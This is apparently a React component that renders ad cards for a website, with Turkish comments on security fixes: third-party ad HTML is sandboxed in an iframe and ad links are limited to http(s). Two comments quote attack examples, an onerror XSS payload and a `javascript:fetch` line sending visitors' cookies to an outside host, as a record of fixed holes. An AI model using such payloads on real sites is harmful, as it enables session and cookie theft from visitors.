"use client";

import { useState } from "react";
import { assetUrl, mediaUrl } from "@/lib/media";
import { supabaseBrowser } from "@/lib/supabase/client";
import { useReklamGosterimi } from "@/lib/reklam-gosterim";
import { useSozluk } from "@/i18n/SozlukBaglami";
import type { YuvaReklami } from "@/lib/reklam-turleri";

/* ══════════════════════════════════════════════════════════════
   REKLAM KARTI

   ⚠ ÇİZİM AYRI DOSYADA.
   `AdSlot` yalnızca reklamın olup olmadığına bakıyor;
   görünüm burada. İkisi bir aradayken dosya okunmaz hâle
   gelmişti.
   ══════════════════════════════════════════════════════════════ */

/** 50: veri sunucudan (lib/reklam-paketi.ts) — tür ortak dosyada */
export type Ad = YuvaReklami;

export default function AdKart({ ad }: { ad: Ad }) {
  /* Kancalar gibi, erken dönüşten ÖNCE: gömülü reklam dalı da sözlüğü kullanıyor */
  const d = useSozluk();
  /* 50: görsel depodan silinmişse kırık simge ve alt metin yerine nötr kutu (yer değişmez) */
  const [bozuk, setBozuk] = useState(false);
  /* 70: kart ekranda yarısından çoğu görününce gösterim bildirilir (lib/reklam-gosterim) */
  const [el, setEl] = useState<HTMLDivElement | null>(null);
  useReklamGosterimi(el, [ad.id]);
  /*
   * ⚠ GÖMÜLÜ KOD AYRI ELE ALINIYOR.
   * Dış reklam ağları kendi HTML'ini veriyor; kart düzenine
   * sokmak çizimi bozuyordu.
   *
   * ┌─ ARTIK KUM HAVUZUNDA 🔒 ───────────────────────────────────┐
   * │ Bu HTML `dangerouslySetInnerHTML` ile SİTENİN KÖKENİNDE    │
   * │ çalışıyordu. Yazma yetkisi `reklam` rolünde; o rol         │
   * │ bilerek düşük güvenli — tek işi reklam yönetmek. Yani      │
   * │ ele geçen ya da kötü niyetli bir reklam hesabı             │
   * │ `<img src=x onerror=…>` yazarak HER ziyaretçinin — admin   │
   * │ dâhil — oturumunda kod çalıştırabiliyordu.                 │
   * │                                                              │
   * │ Çözüm reklamı kaldırmak değil, KÖKENDEN ÇIKARMAK:          │
   * │ `srcDoc` ile ayrı bir çerçeveye konuyor ve `sandbox`        │
   * │ `allow-same-origin` İÇERMİYOR. Reklam betiği çalışıyor     │
   * │ (ağlar buna ihtiyaç duyar) ama opak bir kökende: ana       │
   * │ belgeye, çerezlere, `localStorage`a ve oturuma erişemiyor. │
   * │                                                              │
   * │ ⚠ `allow-same-origin` EKLENMEMELİ — eklenirse kum havuzu  │
   * │   anlamını yitirir ve açık geri gelir.                     │
   * └──────────────────────────────────────────────────────────────┘
   */
  if (ad.embed_html) {
    return (
      <div ref={setEl} style={{ margin: "var(--g) 0" }}>
        <div className="eyebrow muted" style={{ marginBottom: 6 }}>
          {d.common.ad}
        </div>
        {/*
          32 (G-05): kod AYRI ADRESTEN kendi politikasıyla (bkz. api/kg-cerceve); srcDoc sitenin nonce'lu
          politikasını devralıp reklamı kırardı. Açılır pencere kum havuzundan kaçamaz (escape kalktı).
        */}
        <iframe
          title={d.common.ad}
          src={`/api/kg-cerceve/${encodeURIComponent(ad.id)}`}
          sandbox="allow-scripts allow-popups"
          referrerPolicy="no-referrer"
          loading="lazy"
          style={{
            display: "block", width: "100%", border: 0,
            /* Ağlar genelde 250px yüksekliğinde yayın veriyor */
            height: 260, colorScheme: "normal",
          }}
        />
      </div>
    );
  }

  /*
   * 53: panelden yüklenen reklam görseli TEK DOSYA (`kg/<damga>-<rastgele>.png`, kitaplıktan `library/…`):
   * adres anahtarın kendisi. Bot klasörüne (`media/…`, uzantısız) eklenen biçim adı yalnız o durumda; eskiden her
   * anahtara `/card.avif` ekleniyor, panelden yüklenen yuva reklamının görseli sitede açılmıyordu.
   */
  const gorsel = ad.image_key
    ? (/\.[a-z0-9]{2,5}$/i.test(ad.image_key) ? assetUrl(ad.image_key) : mediaUrl(ad.image_key))
    : null;
  /* Şema denetimi — bkz. dosya sonundaki `guvenliHedef` notu */
  const hedef = guvenliHedef(ad.target_url);


  const ic = (
    <div
      style={{
        border: "1px solid var(--bd-kart)",
        borderRadius: "var(--radius)",
        background: "var(--s1)",
        padding: 14,
        overflow: "hidden",
      }}
    >
      <div className="eyebrow muted" style={{ marginBottom: 8 }}>
        {d.common.ad}{ad.advertiser ? ` · ${ad.advertiser}` : ""}
      </div>

      <div style={{ display: "flex", gap: 12, alignItems: "center" }}>
        {gorsel && (
          /*
           * 50: kart sayfayla birlikte geliyor; görsel kutusu sabit (120×80), inince yer değişmiyor.
           * Solarak gelişi sitenin genel betiği yapıyor (lib/gorsel-yumusak.ts). Görsel açılamazsa
           * (depodan silinmiş) kutu nötr zeminle kalır.
           */
          <span aria-hidden={bozuk || undefined}
            style={{ display: "block", width: 120, height: 80, borderRadius: 14, flexShrink: 0, overflow: "hidden", background: "var(--s2)" }}>
            {bozuk ? null : (
              <img
                src={gorsel}
                alt={ad.headline ?? d.common.ad}
                loading="lazy"
                decoding="async"
                onError={() => setBozuk(true)}
                /* hidratlamadan önce başarısız olmuşsa (olay kaçtı) bağlanırken anlaşılır */
                ref={(el) => { if (el && el.complete && el.naturalWidth === 0 && el.currentSrc) setBozuk(true); }}
                style={{ display: "block", width: 120, height: 80, objectFit: "cover" }}
              />
            )}
          </span>
        )}

        <div style={{ minWidth: 0 }}>
          {ad.headline && (
            <div style={{ fontWeight: 700, marginBottom: 4 }}>
              {ad.headline}
            </div>
          )}
          {ad.body && (
            <div className="muted" style={{ fontSize: 14 }}>
              {ad.body}
            </div>
          )}
          {ad.cta_label && (
            <div
              style={{
                marginTop: 8, fontSize: 13,
                fontWeight: 600, color: "var(--accent)",
              }}
            >
              {ad.cta_label}
            </div>
          )}
        </div>
      </div>
    </div>
  );

  return (
    <div ref={setEl} style={{ margin: "var(--g) 0" }}>
      {hedef ? (
        <a
          href={hedef}
          target="_blank"
          /* ⚠ `sponsored` ZORUNLU — arama motorları için */
          rel="noopener noreferrer sponsored"
          onClick={() => {
            /* 70: yerleşim tıklaması (kişi başına 30 dk); gömülü kodun tıklaması kendi çerçevesinde, sayılamaz */
            void supabaseBrowser()
              .rpc("reklam_yuva_tiklandi", { p_id: ad.id })
              .then(() => undefined, () => undefined);
          }}
        >
          {ic}
        </a>
      ) : ic}
    </div>
  );
}

/**
 * Reklam hedefi — YALNIZCA http(s).
 *
 * ┌─ `javascript:` ŞEMASI GEÇİYORDU ⚠️ ────────────────────────┐
 * │ `href={ad.target_url}` değeri veritabanından geliyor ve     │
 * │ şema denetimi yoktu. `reklam` rolündeki bir hesap           │
 * │ `javascript:fetch('https://…?c='+document.cookie)` yazarak  │
 * │ tıklayan her okurda kod çalıştırabiliyordu; `data:` ve      │
 * │ `intent:` de aynı kapıdan geçiyordu.                        │
 * │                                                              │
 * │ Artık adres ayrıştırılıyor ve yalnızca `http`/`https`       │
 * │ kabul ediliyor; gerisi bağlantısız kart olarak çiziliyor.  │
 * └──────────────────────────────────────────────────────────────┘
 */
function guvenliHedef(ham: string | null): string | null {
  if (!ham) return null;
  const y = ham.trim();
  try {
    const u = new URL(y);
    return u.protocol === "https:" || u.protocol === "http:" ? u.toString() : null;
  } catch {
    /* Göreli adres (kendi sitemiz) — tek "/" ile başlamalı */
    return /^\/[^/\\]/.test(y) ? y : null;
  }
}
